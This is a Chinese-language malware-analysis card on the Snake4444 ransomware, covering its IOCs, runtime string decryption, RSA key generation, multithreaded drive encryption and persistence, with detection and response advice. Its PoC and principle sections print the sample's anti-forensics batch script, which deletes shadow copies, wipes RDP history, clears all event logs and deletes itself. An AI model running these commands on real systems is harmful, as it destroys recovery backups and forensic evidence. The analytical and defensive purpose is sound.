---
id: code-analysis-reverse-windows-snake4444-ransomware-string-decrypt-bat-antiforensics
title: Snake4444 勒索样本分析：运行时字符串解密、RSA 密钥与多线程加密，临时 BAT 删卷影/清 RDP 与日志/自删
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: snake4444-ransomware-string-decrypt-bat-antiforensics
tags:
- windows
- ransomware
- malware-analysis
- reverse-engineering
- dynamic-debugging
- string-decryption
- rsa
- multi-thread
- anti-forensics
- vssadmin
- wevtutil
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V923
  verified_at: '2026-11-17T20:24:09+08:00'
  notes: 已对照原文与 16 张关键图核对：哈希/大小/编译器（图01/06）、勒索信邮箱（图04）、RSA/EC 字符串（图07）、导入表（图09）、.Snake4444 与 HOW_TO_BACK_FILES 运行时解密（图14/15）、64 位十六进制 ID 文件（图23/24）、FileOperation 重试 10 次 Sleep(0x3E8)（图22）、rsa_genkey（图25）、GetLogicalDrives/GetDriveTypeA 3/2/4（图26）、CreateThread/WaitForMultipleObjects（图27）、%TEMP%\tmp85C2.tmp.bat（图30）、BAT 内容（图31）、cmd /c del 自删（图32）均与卡片一致。修正：1) BAT 实际含 reg add ...Terminal Server Client\Servers 一行，已补入 PoC 与原理；2) 字符串 id-ea-PublicKey 实为 id-ecPublicKey，已更正。medium 恰当：RSA 密钥用途与文件加密算法为原文推断、未完整还原；库内关联链卡均存在；dedup 仅 related（无同一样本/同链卡），dup-scan 无涉及 pair。恶意样本无 affected_versions。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-snake4444-ransomware-string-decrypt-bat-antiforensics/
draft: false
kb_aliases:
- Snake4444 勒索
- .Snake4444 后缀
- HOW_TO_BACK_FILES.txt
- 加密病毒动态分析
- rsa_genkey 勒索
- vssadmin 删卷影 BAT
- 勒索病毒自删 BAT
---

## 一句话结论

一个 51,712 字节的 VC++2013 PE32 样本把 `.Snake4444` 后缀与 `HOW_TO_BACK_FILES.txt` 勒索信名以运行时解密字符串的形式隐藏，静态字符串里只露出 RSA/OpenSSL 算法名；用 x64dbg 在文件操作前对解密函数下断即可恢复隐藏字符串，并跟随出完整行为：收集硬件信息、自拷贝到 `%LOCALAPPDATA%`、注册表持久化、生成 RSA 密钥对、枚举固定磁盘并多线程加密，最后用临时 BAT 删除卷影副本、清理 RDP 历史与事件日志并自删。

## 原理

- **样本画像（IOC）**：PE32 GUI Intel 80386，51,712 字节，编译指纹为 Microsoft Visual C++ 2013 / Linker 12.0，只有一个区块；SHA256 `a5880b76fca3e1f13356bdfde1cd2b8b3e6d316f068a593c3776f60e96e3da8a`，SHA1 `c6cbf8dd6dda8388a6b5860a62091808e2b4d2bf`，MD5 `c120f323c78d046c991f0efe45f3819c`。受害者文件被改名加 `.Snake4444` 后缀，桌面出现 `HOW_TO_BACK_FILES.txt`（含个人 ID 与联系邮箱 china.helper@aol.com / china.helper@india.com）。
- **静态线索指向 RSA**：字符串表中出现 `sha224WithRSAEncryption`、`sha256WithRSAEncryption`、`RSASSA-PSS`、`id-ecPublicKey`、`id-ecDH` 等 OpenSSL/WinCrypt 风格算法名，说明样本使用非对称加密保护文件密钥；导入表出现 `FindFirstFileW`/`FindNextFileW`/`CopyFileW`/`MoveFileExW`/`SetFileAttributesW`/`MultiByteToWideChar`，指向文件遍历与批量改写。
- **字符串混淆**：`.Snake4444` 与 `HOW_TO_BACK_FILES.txt` 不是明文，而是由解密函数（文中 sub_408B19）在运行时生成；单区块 `.rdata` 中只能看到密文。动态调试时在 `GetModuleFileNameW` 之后、解密函数调用处下断，内存中即可出现 `.Snake4444` 与 `HOW_TO_BACK_FILES.txt`——这是"静态看不懂就动态看解密结果"的典型场景。
- **自我安装与持久化**：`GetModuleFileNameW` 取自身路径 → `GetEnvironmentVariableW` 先取 `LOCALAPPDATA`、失败再取 `APPDATA`，经 `PathAddBackslashW`/`PathFindFileNameW` 拼出 `%LOCALAPPDATA%\<样本名>` → `CopyFileW` 复制自身 → `RegOperation` 写注册表实现持久化。
- **指令内硬件信息与 ID**：`sub_4088F4` 获取计算机硬件信息供密钥/标识生成；内存中出现由 `C:\...\Users\...\Public\...` 拼接出的 64 位十六进制个人 ID，与勒索信中的 ID 一致，并落盘为同名文件。
- **RSA 密钥**：调用 `rsa_genkey` 相关函数生成 RSA 密钥对，并将公钥等信息写入文件（原文由函数上下文与写文件行为推断，未完整还原算法实现）。
- **多线程加密**：`GetLogicalDrives` + `GetDriveTypeA`（返回 3/2/4 的固定盘）拼出各盘根路径；对每个盘 `CreateThread` 创建线程，`WaitForMultipleObjects` 等待全部结束。线程体调用 `FileOperation` 处理文件，失败重试 10 次、每次 `Sleep(0x3E8)`，提高对占用文件的成功率。
- **反取证与自删 BAT**：`GetTempPathW` + `GetTempFileNameW`（前缀 `tmp`）创建 `%TEMP%\tmpXXXX.tmp.bat`，追加 `.bat` 扩展；BAT 内容依次执行：`vssadmin.exe Delete Shadows /All /Quiet` 删除卷影副本、`reg delete "HKCU\...\Terminal Server Client\Default" /va /f` 与 `reg delete "...\Terminal Server Client\Servers" /f` 清 RDP 历史、`reg add "...\Terminal Server Client\Servers"` 重建该键、`cd %userprofile%\documents` 后 `attrib Default.rdp -s -h` 与 `del Default.rdp` 删 RDP 记录、`for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"` 清空事件日志，最后 `cmd /c del <样本路径> > nul` 自删，阻断恢复与取证线索。

## 触发条件

- 运行于 Windows 主机；以当前用户权限即可写 `%LOCALAPPDATA%` 与 HKCU 注册表，删卷影/清事件日志需管理员权限才实际生效。
- 磁盘可枚举、目标文档可写；样本运行后会遍历固定盘并加密可写文件。
- 分析侧：需要可调试样本的环境（虚拟机+快照），静态工具（DIE/IDA）与动态工具（x64dbg、行为监控）配合。

## 分析步骤

1. **静态画像**：查壳/编译器（Detect It Easy：PE32、VC++2013、单区块），看区块与导入表，提取 RSA 相关字符串作为加密算法线索。
2. **行为基线**：在虚拟机中运行，记录加密效果（后缀、勒索信、ID 文件），用火绒/Procmon 观察文件、注册表、进程事件。
3. **定位关键函数**：IDA 从 `start` 跟到唯一主逻辑函数，标出解密函数、硬件信息函数、环境变量/自拷贝、注册表操作、RSA 生成、盘符枚举、线程创建等节点。
4. **动态恢复字符串**：x64dbg 在 `GetModuleFileNameW` 后的解密函数调用处下断，记录解密后的内存内容（`.Snake4444`、`HOW_TO_BACK_FILES.txt`，以及后续的 ID/路径）。
5. **确认加密线程模型**：跟随 `GetLogicalDrives`/`GetDriveTypeA` 与 `CreateThread`/`WaitForMultipleObjects`，确认按盘/按核心创建线程并对每个文件调用 FileOperation（重试 10 次、间隔 1 秒）。
6. **提取反取证 BAT**：在创建临时文件的函数处下断，取出 `%TEMP%\tmp*.tmp.bat` 内容，记录卷影删除、RDP 历史清理、事件日志清空与自删命令。
7. **整理 IOC**：样本哈希、后缀、勒索信文件名/邮箱、临时 BAT 命名规则与内容特征。

## PoC

无 PoC（样本分析类场景，不提供可执行攻击载荷）。关键行为证据为样本释放的临时 BAT 内容：

```bat
@echo off
vssadmin.exe Delete Shadows /All /Quiet
reg delete "HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Default" /va /f
reg delete "HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Servers" /f
reg add "HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Servers"
cd %userprofile%\documents\
attrib Default.rdp -s -h
del Default.rdp
for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"
```

自删动作由调用方以 `cmd /c del "<样本路径>" > nul` 形式追加执行。

## 变体与关联

- 关联：[[code-analysis-reverse-windows-swift-ransomware-startup-wallpaper-oeminfo-legalnotice]]（同类勒索样本的持久化与勒索展示分析）、[[code-analysis-reverse-windows-ransomware-large-file-intermittent-encryption-three-128kb]]（大文件间歇加密策略分析）。
- 关联：[[pentest-persistence-windows-wevtutil-el-cl-batch-clear-eventlog]]（wevtutil 批量清日志）、[[defense-incident-response-ransomware-pre-encryption-cleanup]]（加密前清理行为）、[[defense-forensics-ransomware-entry-host-encrypted-last]]（取证侧的宿主判断）。
- 变体：运行时字符串解密是通用保护手段，可隐藏后缀/勒索信名/密钥名/URL 等任意配置；同类样本可先找"写内存后立即使用的解密函数"再下断。

## 检测与防御

- **检测**：`%TEMP%` 下出现 `tmp*.tmp.bat` 且内容含 `vssadmin Delete Shadows`/`wevtutil el`/`reg delete ... Terminal Server Client`；进程树 `cmd.exe → vssadmin/wevtutil`；`%LOCALAPPDATA%` 下出现与首次执行样本同名的可执行文件；HKCU Run 键异常新增；文件批量改名并追加固定后缀。
- **防御**：启用受控文件夹访问与 EDR 规则拦截 `vssadmin delete shadows`/`wevtutil cl`；卷影副本与备份离线保存；日志实时外发；限制普通用户对 `%LOCALAPPDATA%` 自启动与注册表 Run 的写入；对未知 PE 先在沙箱/虚拟机运行并保留快照。
- **应急**：发现 `.Snake4444` 后缀与 `HOW_TO_BACK_FILES.txt` 即按勒索事件处置；优先保留临时 BAT、样本与内存镜像，再评估卷影/备份恢复。
